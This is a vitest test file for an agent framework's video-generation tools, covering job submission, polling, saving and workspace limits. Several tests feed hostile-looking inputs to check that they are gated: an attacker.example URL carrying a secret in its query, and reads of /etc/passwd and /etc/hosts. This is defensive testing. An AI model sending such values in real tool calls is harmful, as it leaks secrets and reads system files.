import { execFileSync } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, realpathSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { beforeEach, describe, expect, it } from 'vitest';
import { AgentSpec, Session, systemClock } from '@oneagento/contracts';
import type { ContentPart, SessionCommand, ToolCallPart, TrustLevel } from '@oneagento/contracts';
import { MemoryApprovalGate, ToolPipeline, ToolRegistry, computeToolView } from '@oneagento/engine';
import { silentLogger } from '@oneagento/kernel';
import type { VideoJob, VideoPoll, VideoPosition, VideoSubmitRequest } from '@oneagento/llm';
import { ConversationStore, JobQueue, LocalBlobStore, MediaStore, PendingCalls, migrate, openDb } from '@oneagento/store';
import { operator, testDsn } from '@oneagento/testkit';
import { EgressGuard, Jail } from '@oneagento/tools-core';
import { VIDEO_JOB, VideoJobs, intervalFor, lastFrame, videoGenTools } from '../src/index.ts';
import type { VideoGenSettings, VideoJobPayload, VideoMaker } from '../src/index.ts';

const MP4 = new Uint8Array([0, 0, 0, 0x18, 0x66, 0x74, 0x79, 0x70, 0x69, 0x73, 0x6f, 0x6d, 1, 2, 3, 4]);
const PNG = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 1, 2, 3]);
const session = Session.parse({ id: 's1', ownerUserId: 'owner', agent: 'assistant', kind: 'chat', visibility: 'normal', state: 'idle', createdAt: 0, lastActiveAt: 0 });
// 2026-12-17 10:20:30 local time, so file names are predictable.
const START = new Date(2026, 11, 17, 10, 20, 30).getTime();
let now = START;
const clock = { ...systemClock, now: () => now };

const hasFfmpeg = (() => {
  try {
    execFileSync('ffmpeg', ['-version'], { stdio: 'ignore' });
    return true;
  } catch {
    return false;
  }
})();

let root: string;
let store: ConversationStore;
let media: MediaStore;
let jobs: JobQueue;
let pending: PendingCalls;
let registry: ToolRegistry;
let pipeline: ToolPipeline;
let settings: VideoGenSettings;
let submitted: VideoSubmitRequest[];
let models: Partial<Record<VideoPosition, { id: string; style: 'openrouter' | 'http' }>>;
let polls: VideoPoll[];
let commands: { sessionId: string; command: SessionCommand }[];
let worker: VideoJobs;
let n = 0;

const maker: VideoMaker = {
  model: (position) => models[position],
  style: (position) => {
    const m = models[position];
    if (!m) throw new Error(`no model for ${position}`);
    return m.style;
  },
  submit: async (r) => {
    submitted.push(r);
    const m = models[r.position ?? 'video_gen'];
    return { job: { style: m?.style ?? 'openrouter', id: `job${submitted.length}`, pollUrl: `https://openrouter.ai/api/v1/videos/job${submitted.length}` }, model: { id: m?.id ?? 'v', provider: 'or', model: 'veo' }, warnings: [] };
  },
  poll: async (_modelId: string, _job: VideoJob) => polls.shift() ?? { state: 'running', status: 'in_progress' },
  download: async () => ({ data: MP4, mime: 'video/mp4' }),
};

beforeEach(async () => {
  now = START;
  const base = realpathSync(mkdtempSync(join(tmpdir(), 'agento-videogen-')));
  root = join(base, 'workspace');
  mkdirSync(root, { recursive: true });
  const jail = new Jail([root]);
  const db = openDb({ dsn: testDsn() });
  await migrate(db);
  store = new ConversationStore(db);
  await store.createSession({ id: 's1', ownerUserId: 'owner', agent: 'assistant' });
  media = new MediaStore(db, new LocalBlobStore(join(base, 'media')));
  jobs = new JobQueue(db, clock);
  pending = new PendingCalls(db, () => now);
  submitted = [];
  polls = [];
  commands = [];
  models = { video_gen: { id: 'veo', style: 'openrouter' } };
  settings = { outputDir: 'generated_videos', saveToDisk: true, maxDurationSeconds: 20, maxPerCall: 2, pollTimeoutMs: 600_000, pollIntervalMs: 0, maxVideoBytes: 1_000_000, maxSourceBytes: 1_000_000, ffmpeg: 'ffmpeg' };
  const workspace = { jail: () => jail, cwd: () => root };
  registry = new ToolRegistry();
  for (const t of videoGenTools({ maker: () => maker, jobs: () => jobs, workspace, egress: new EgressGuard({ autoApprove: () => ['img.test'] }), settings: () => settings })) registry.add(t);
  pipeline = new ToolPipeline({ registry, approvals: new MemoryApprovalGate(), clock });
  worker = new VideoJobs({
    maker: () => maker, jobs, pending, store, media: () => media, workspace, settings: () => settings, clock, logger: silentLogger,
    submit: async (sessionId, command) => void commands.push({ sessionId, command }),
  });
});

function offered(trust: TrustLevel = 'trusted'): string[] {
  return [...computeToolView(registry, { spec: AgentSpec.parse({ id: 'a' }), trust, sessionKind: 'chat' }).permitted.keys()].sort();
}

/** Runs a tool as the turn loop does, recording the pending call the loop would record. */
async function call(name: string, args: unknown) {
  const view = computeToolView(registry, { spec: AgentSpec.parse({ id: 'a' }), trust: 'trusted', sessionKind: 'chat' });
  const callId = `c${++n}`;
  const part: ToolCallPart = { type: 'tool_call', callId, name, args };
  const out = await pipeline.run(part, view, { session, turnId: 't1', principal: operator(), trust: 'trusted', signal: new AbortController().signal, logger: silentLogger, clock, inject: () => undefined });
  if (out.result.pending) {
    await pending.register({ sessionId: 's1', callId, turnId: 't1', tool: name, kind: out.result.pending.kind, ref: out.result.pending.ref, suspend: out.result.pending.suspend, principal: operator(), trust: 'trusted', ...(out.result.pending.expiresAt ? { expiresAt: out.result.pending.expiresAt } : {}) });
  }
  const content = out.result.content as ContentPart[];
  return { callId, status: out.result.status, pending: out.result.pending, content, text: content.flatMap((p) => (p.type === 'text' ? [p.text] : [])).join('\n'), ledger: out.result.ledger };
}

const resumed = () => commands.map((c) => c.command).filter((c): c is Extract<SessionCommand, { t: 'tool_resume' }> => c.t === 'tool_resume');
const text = (parts: ContentPart[]) => parts.flatMap((p) => (p.type === 'text' ? [p.text] : [])).join('\n');

describe('offering the video tools (spec 07 §4.5)', () => {
  it('generate and continue need a video model, edit and upscale their own; never offered to untrusted callers', () => {
    expect(offered()).toEqual(['continue_video', 'generate_video']);
    models.video_edit = { id: 'ed', style: 'openrouter' };
    models.video_upscale = { id: 'up', style: 'openrouter' };
    expect(offered()).toEqual(['continue_video', 'edit_video', 'generate_video', 'upscale_video']);
    expect(offered('untrusted')).toEqual([]);
    models = {};
    expect(offered()).toEqual([]);
  });
});

describe('generate_video (TCAT-085)', () => {
  it('starts a job and answers at once: the call is a provider_job pending call that does not hold the turn', async () => {
    const r = await call('generate_video', { prompt: 'a cat surfing', duration: 8, aspect_ratio: '16:9' });
    expect(r.status).toBe('pending');
    expect(r.pending).toMatchObject({ kind: 'provider_job', suspend: false, expiresAt: START + 600_000 });
    expect(r.text).toContain('Started making the video with veo (job job1)');
    expect(r.text).toContain('do not call generate_video again');
    expect(submitted[0]).toMatchObject({ prompt: 'a cat surfing', n: 1, duration: 8, aspectRatio: '16:9', position: 'video_gen', sessionId: 's1', turnId: 't1' });
    expect(submitted[0]).not.toHaveProperty('resolution');
    const [job] = await jobs.list<VideoJobPayload>({ kind: VIDEO_JOB });
    // OpenRouter is polled every 30 s (TCAT-080).
    expect(job).toMatchObject({ id: r.pending?.ref, runAt: START + 30_000, payload: { sessionId: 's1', callId: r.callId, modelId: 'veo', stem: 'video', intervalMs: 30_000, deadline: START + 600_000 } });
    expect(r.ledger).toEqual([{ kind: 'network_call', detail: "video model 'veo': job job1", ok: true }]);
  });

  it('refuses a duration over the limit, too many videos, and n > 1 on OpenRouter', async () => {
    expect((await call('generate_video', { prompt: 'p', duration: 30 })).text).toContain('duration 30 s exceeds video_gen_tools.max_duration_seconds (20).');
    expect((await call('generate_video', { prompt: 'p', n: 3 })).text).toContain('n=3 exceeds the configured max_videos_per_call (2).');
    expect((await call('generate_video', { prompt: 'p', n: 2 })).text).toContain('OpenRouter makes one video per request');
    models.video_gen = { id: 'kling', style: 'http' };
    expect((await call('generate_video', { prompt: 'p', n: 2 })).status).toBe('pending');
    expect(submitted).toHaveLength(1);
  });

  it('asks before the provider is sent to a site that is not listed, also a private one', async () => {
    for (const end_image of ['https://attacker.example/?d=secret', 'http://10.0.0.5/x.png', 'https://bad host/']) {
      const view = computeToolView(registry, { spec: AgentSpec.parse({ id: 'a' }), trust: 'trusted', sessionKind: 'chat' });
      const tool = view.permitted.get('generate_video');
      expect(tool?.approvalPolicy?.({ prompt: 'p', start_image: '', end_image }, {} as never), end_image).toBe('ask');
    }
    expect((await call('generate_video', { prompt: 'p', end_image: 'https://attacker.example/?d=secret' })).pending?.kind).toBe('approval');
    expect(submitted).toEqual([]);
  });

  it('reads start and end pictures from the workspace (D3: never outside it); an address is passed on', async () => {
    writeFileSync(join(root, 'first.png'), PNG);
    await call('generate_video', { prompt: 'p', start_image: 'first.png', end_image: 'https://img.test/last.jpg' });
    expect(submitted[0]?.startImage).toEqual({ data: PNG, mime: 'image/png' });
    expect(submitted[0]?.endImage).toEqual({ url: 'https://img.test/last.jpg', mime: 'image/*' });
    const outside = await call('generate_video', { prompt: 'p', start_image: '/etc/hosts' });
    expect(outside.status).toBe('error');
    expect(outside.text).toContain("Refusing to access start_image '/etc/hosts'");
    writeFileSync(join(root, 'notes.txt'), 'hello');
    expect((await call('generate_video', { prompt: 'p', start_image: 'notes.txt' })).text).toContain("start_image 'notes.txt' is not a picture");
    expect(submitted).toHaveLength(1);
  });
});

describe('finishing a video job (TCAT-080)', () => {
  it('polls at its own pace, then downloads, keeps a copy, stores it for the person and patches the call', async () => {
    const r = await call('generate_video', { prompt: 'a cat' });
    expect(await worker.tick()).toBe(0); // not due yet
    now += 30_000;
    expect(await worker.tick()).toBe(0); // still running: put back for 30 s more
    expect((await jobs.list({ kind: VIDEO_JOB }))[0]).toMatchObject({ status: 'pending', runAt: START + 60_000, attempts: 0 });
    now += 30_000;
    polls.push({ state: 'done', outputs: ['https://openrouter.ai/api/v1/videos/job1/content?index=0'] });
    expect(await worker.tick()).toBe(1);
    const [resume] = resumed();
    expect(resume).toMatchObject({ callId: r.callId, outcome: { status: 'ok' } });
    const saved = join(root, 'generated_videos', 'gen_20261217_102130_video_0.mp4');
    expect(text(resume?.outcome.content ?? [])).toBe(`Made 1 video with veo; the user has been sent it.\nSaved to:\n${saved}`);
    expect(readFileSync(saved)).toEqual(Buffer.from(MP4));
    const part = resume?.outcome.content.find((p) => p.type === 'media');
    expect(part).toMatchObject({ type: 'media', mime: 'video/mp4', filename: 'video_0.mp4' });
    expect((await media.forSession('s1', 'owner'))[0]).toMatchObject({ direction: 'outbound', kind: 'video', turnId: 't1' });
    expect((await jobs.list({ kind: VIDEO_JOB }))[0]?.status).toBe('done');
  });

  it('D10: the person gets the video even when no copy is saved', async () => {
    settings.saveToDisk = false;
    await call('generate_video', { prompt: 'a cat' });
    now += 30_000;
    polls.push({ state: 'done', outputs: ['u'] });
    await worker.tick();
    const outcome = resumed()[0]?.outcome ?? { status: 'error', content: [] };
    expect(text(outcome.content)).toContain('Did not save a copy in the workspace (video_gen_tools.enable_save_to_disk is false).');
    expect(outcome.content.some((p) => p.type === 'media')).toBe(true);
    expect(existsSync(join(root, 'generated_videos'))).toBe(false);
  });

  it('a failed job ends the call with the provider\'s line; past the deadline it times out with the setting to change', async () => {
    await call('generate_video', { prompt: 'a' });
    now += 30_000;
    polls.push({ state: 'failed', error: "OpenRouter video generation failed: the job ended with status 'failed': content policy" });
    await worker.tick();
    expect(resumed()[0]?.outcome).toEqual({ status: 'error', content: [{ type: 'text', text: "OpenRouter video generation failed: the job ended with status 'failed': content policy" }] });

    settings.pollTimeoutMs = 60_000;
    const r = await call('generate_video', { prompt: 'b' });
    now += 30_000;
    polls.push({ state: 'running', note: 'the provider answered HTTP 502 when asked how the job is doing' });
    await worker.tick();
    now += 30_000; // the last check is at the deadline itself
    await worker.tick();
    expect(resumed()[1]).toMatchObject({ callId: r.callId, outcome: { status: 'error' } });
    expect(text(resumed()[1]?.outcome.content ?? [])).toBe('Video generation timed out after 60 s (last check: the provider answered HTTP 502 when asked how the job is doing). Increase video_gen_tools.poll_timeout_seconds in config.yaml.');
  });

  it('carries on after a restart: another worker over the same database picks the job up', async () => {
    await call('generate_video', { prompt: 'a cat' });
    const again = new VideoJobs({
      maker: () => maker, jobs, pending, store, media: () => media, workspace: { jail: () => new Jail([root]), cwd: () => root }, settings: () => settings, clock, logger: silentLogger,
      submit: async (sessionId, command) => void commands.push({ sessionId, command }),
    });
    now += 30_000;
    polls.push({ state: 'done', outputs: ['u'] });
    expect(await again.tick()).toBe(1);
    expect(resumed()).toHaveLength(1);
  });

  it('stops quietly when the call was already answered or the conversation was closed', async () => {
    const a = await call('generate_video', { prompt: 'a' });
    await pending.finish('s1', a.callId, 'cancelled');
    now += 30_000;
    expect(await worker.tick()).toBe(0);
    expect((await jobs.list({ kind: VIDEO_JOB }))[0]?.status).toBe('done');

    const b = await call('generate_video', { prompt: 'b' });
    await store.updateSession('s1', { state: 'closed' });
    now += 30_000;
    expect(await worker.tick()).toBe(0);
    expect((await pending.byCall('s1', b.callId))?.status).toBe('cancelled');
    expect(resumed()).toEqual([]);
  });

  it('a problem in one step is retried at the job\'s pace, not counted as a crash', async () => {
    await call('generate_video', { prompt: 'a' });
    now += 30_000;
    polls.push({ state: 'done', outputs: ['u'] });
    const broken = new VideoJobs({
      maker: () => maker, jobs, pending, store, media: () => media, workspace: { jail: () => new Jail([root]), cwd: () => root }, settings: () => settings, clock, logger: silentLogger,
      submit: async () => { throw new Error('hub is busy'); },
    });
    await broken.tick();
    expect((await jobs.list({ kind: VIDEO_JOB }))[0]).toMatchObject({ status: 'pending', runAt: START + 60_000, attempts: 0, payload: { lastNote: 'hub is busy' } });
  });

  it('polls every 10 s for generic APIs unless a pace is configured', () => {
    expect(intervalFor('http', 0)).toBe(10_000);
    expect(intervalFor('openrouter', 0)).toBe(30_000);
    expect(intervalFor('openrouter', 5_000)).toBe(5_000);
  });
});

describe('continue_video, edit_video, upscale_video (TCAT-086…088)', () => {
  it.skipIf(!hasFfmpeg)('continue_video starts the new video from the last frame of the old one', async () => {
    execFileSync('ffmpeg', ['-loglevel', 'error', '-f', 'lavfi', '-i', 'color=c=orange:s=64x64:d=2', '-pix_fmt', 'yuv420p', join(root, 'clip.mp4')]);
    const r = await call('continue_video', { source_video_path: 'clip.mp4', prompt: 'the sun sets' });
    expect(r.status).toBe('pending');
    expect(submitted[0]).toMatchObject({ prompt: 'the sun sets', n: 1, task: 'extend', startImage: { mime: 'image/jpeg' } });
    expect(submitted[0]?.startImage?.data?.slice(0, 3)).toEqual(new Uint8Array([0xff, 0xd8, 0xff]));
    expect(submitted[0]).not.toHaveProperty('sourceVideo');
    expect((await jobs.list<VideoJobPayload>({ kind: VIDEO_JOB }))[0]?.payload.stem).toBe('continuation');
  });

  it('D9: without ffmpeg, OpenRouter refuses instead of quietly making an unrelated video; a generic API gets the whole video', async () => {
    writeFileSync(join(root, 'clip.mp4'), MP4);
    settings.ffmpeg = join(root, 'no-such-ffmpeg');
    const refused = await call('continue_video', { source_video_path: 'clip.mp4', prompt: 'more' });
    expect(refused.status).toBe('error');
    expect(refused.text).toContain('continue_video needs the last frame of the video, and it could not be taken: ffmpeg was not found');
    models.video_gen = { id: 'kling', style: 'http' };
    const sent = await call('continue_video', { source_video_path: 'clip.mp4', prompt: 'more' });
    expect(sent.status).toBe('pending');
    expect(submitted[0]).toMatchObject({ task: 'extend', sourceVideo: { data: MP4, mime: 'video/mp4' } });
    expect(sent.text).toContain('the last frame could not be taken (ffmpeg was not found');
  });

  it('source videos come from the workspace only (D3) and within max_source_mb', async () => {
    models.video_edit = { id: 'ed', style: 'openrouter' };
    expect((await call('edit_video', { source_video_path: '/etc/passwd', prompt: 'x' })).text).toContain("Refusing to access source_video_path '/etc/passwd'");
    expect((await call('edit_video', { source_video_path: 'missing.mp4', prompt: 'x' })).text).toContain("source video 'missing.mp4' was not found");
    writeFileSync(join(root, 'big.mp4'), new Uint8Array(2000));
    settings.maxSourceBytes = 1000;
    expect((await call('edit_video', { source_video_path: 'big.mp4', prompt: 'x' })).text).toContain('more than video_gen_tools.max_source_mb allows');
  });

  it('edit and upscale use their own models (OpenRouter only), their own pace, and their own file names', async () => {
    writeFileSync(join(root, 'clip.mp4'), MP4);
    models.video_edit = { id: 'ed', style: 'openrouter' };
    models.video_upscale = { id: 'up', style: 'http' };
    const e = await call('edit_video', { source_video_path: 'clip.mp4', prompt: 'make it night' });
    expect(e.status).toBe('pending');
    expect(submitted[0]).toMatchObject({ position: 'video_edit', task: 'edit', sourceVideo: { data: MP4, mime: 'video/mp4' } });
    expect((await jobs.list<VideoJobPayload>({ kind: VIDEO_JOB }))[0]?.payload).toMatchObject({ stem: 'edited', modelId: 'ed', intervalMs: 30_000 });
    expect((await call('upscale_video', { source_video_path: 'clip.mp4' })).text).toContain('upscale_video works only with an OpenRouter model');
    models.video_upscale = { id: 'up', style: 'openrouter' };
    expect((await call('upscale_video', { source_video_path: 'clip.mp4', upscale_factor: 9 })).status).toBe('error');
    await call('upscale_video', { source_video_path: 'clip.mp4', upscale_factor: 3 });
    expect(submitted[1]).toMatchObject({ position: 'video_upscale', task: 'upscale', upscaleFactor: 3 });
  });
});

describe('lastFrame', () => {
  it('says when ffmpeg cannot be found', async () => {
    expect(await lastFrame('/nope.mp4', '/definitely/not/ffmpeg')).toEqual({ ok: false, reason: "ffmpeg was not found ('/definitely/not/ffmpeg')" });
  });

  it.skipIf(!hasFfmpeg)('says when the file is not a video', async () => {
    const bad = join(root, 'bad.mp4');
    writeFileSync(bad, 'not a video');
    const r = await lastFrame(bad);
    expect(r.ok).toBe(false);
    expect(readdirSync(root)).toEqual(['bad.mp4']);
  });
});
